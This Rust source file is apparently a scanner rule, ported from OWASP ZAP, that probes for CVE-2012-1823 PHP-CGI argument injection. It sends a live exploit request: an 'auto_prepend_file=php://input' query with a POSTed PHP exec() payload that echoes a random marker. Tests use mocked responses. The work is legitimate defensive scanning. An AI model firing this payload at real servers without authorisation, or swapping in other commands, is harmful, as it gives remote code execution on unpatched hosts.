//! Remote code execution, CVE-2012-1823 (PHP-CGI argument injection).
//!
//! Ported from OWASP ZAP's `RemoteCodeExecutionCve20121823ScanRule`
//! (zap-extensions `ascanrules`, plugin 20018, Apache-2.0) by way of
//! brainproxy's `scan/active/rules/probes/rce_cve_2012_1823.rs` (Apache-2.0).
//!
//! Posts a PHP payload with the `?-d allow_url_include=1 -d
//! auto_prepend_file=php://input` query a vulnerable PHP-CGI takes as switches;
//! a random marker echoed at the start of the body confirms code ran. Both the
//! Windows and the Unix command are tried (brainproxy has no technology
//! filter). This is an in-band echo check, no out-of-band listener.

use std::sync::LazyLock;

use oxytalon_model::{Confidence, Severity};

use super::common::{NotFound, base_path, fresh_request};
use crate::rule::{AlertDef, Cx};
use crate::util::rand_u64;

static ALERT: AlertDef = AlertDef {
    alert_ref: "20018",
    name: "Remote Code Execution - CVE-2012-1823",
    severity: Severity::High,
    confidence: Confidence::Medium,
    cwe: 20,
    wasc: 20,
    description: "Some PHP versions, when configured to run using CGI, do not correctly handle query strings that \
        lack an unescaped \"=\" character, enabling arbitrary code execution. In this case, an operating system \
        command was caused to be executed on the web server, and the results were returned to the web browser.",
    solution: "Upgrade to the latest stable version of PHP, or use the Apache web server and the mod_rewrite module \
        to filter out malicious requests using the \"RewriteCond\" and \"RewriteRule\" directives.",
    references: &[
        "https://owasp.org/www-community/vulnerabilities/Improper_Data_Validation",
        "https://cheatsheetseries.owasp.org/cheatsheets/Input_Validation_Cheat_Sheet.html",
    ],
};

static ALERTS: [&AlertDef; 1] = [&ALERT];

const ATTACK_PARAM: &str = "?-d+allow_url_include%3d1+-d+auto_prepend_file%3dphp://input";

/// 20 random lowercase letters and digits, fixed for the process (as in ZAP).
static RANDOM_STRING: LazyLock<String> = LazyLock::new(|| {
    const CHARS: &[u8] = b"abcdefghijklmnopqrstuvwxyz0123456789";
    let (mut a, mut b) = (rand_u64(), rand_u64());
    (0..20)
        .map(|i| {
            let r = if i < 10 { &mut a } else { &mut b };
            let c = CHARS[(*r % CHARS.len() as u64) as usize] as char;
            *r /= CHARS.len() as u64;
            c
        })
        .collect()
});

fn payload(command: &str) -> String {
    format!("<?php exec('{command}',$colm);echo join(\"\n\",$colm);die();?>")
}

fn payloads() -> [String; 2] {
    [
        payload(&format!("cmd.exe /C echo {}", *RANDOM_STRING)),
        payload(&format!("echo {}", *RANDOM_STRING)),
    ]
}

fn echoed(body: &[u8], body_str: &str) -> bool {
    body.len() >= RANDOM_STRING.len() && body_str.starts_with(RANDOM_STRING.as_str())
}

async fn run(cx: &Cx<'_>) {
    let target = format!("{}{ATTACK_PARAM}", base_path(cx));
    let not_found = NotFound::learn(cx).await;
    for attack in payloads() {
        if cx.stopped() {
            return;
        }
        let request = fresh_request(cx, "POST", &target, attack.as_bytes());
        let Ok(resp) = cx.send(request).await else {
            continue;
        };
        if not_found.page_200(&resp) && echoed(&resp.body, resp.body_str()) {
            cx.report(
                ALERT
                    .raise(None::<String>, resp.body_str().to_string())
                    .payload(attack),
                &resp,
            );
            return;
        }
    }
}

probe_rule!(RceCve20121823, "active/rce-cve-2012-1823", "Remote Code Execution - CVE-2012-1823", zap: 20018,
    cwe: 20, wasc: 20, Injection, Page, ALERTS, run);

#[cfg(test)]
mod tests {
    use super::super::testkit::*;
    use super::*;

    #[tokio::test]
    async fn echoed_command_is_found() {
        let marker = RANDOM_STRING.clone();
        let f = scan_page(&RceCve20121823, "/index.php", move |r| {
            if r.target.contains("auto_prepend_file") && r.text().contains("<?php") {
                text(200, &format!("{marker}\n"))
            } else {
                html(200, "<html><body>home</body></html>")
            }
        })
        .await;
        assert_eq!(f.len(), 1);
    }

    #[tokio::test]
    async fn patched_php_is_quiet() {
        let f = scan_page(&RceCve20121823, "/index.php", |r| {
            if r.path() == "/index.php" {
                html(200, "home")
            } else {
                not_found()
            }
        })
        .await;
        assert!(f.is_empty());
    }
}
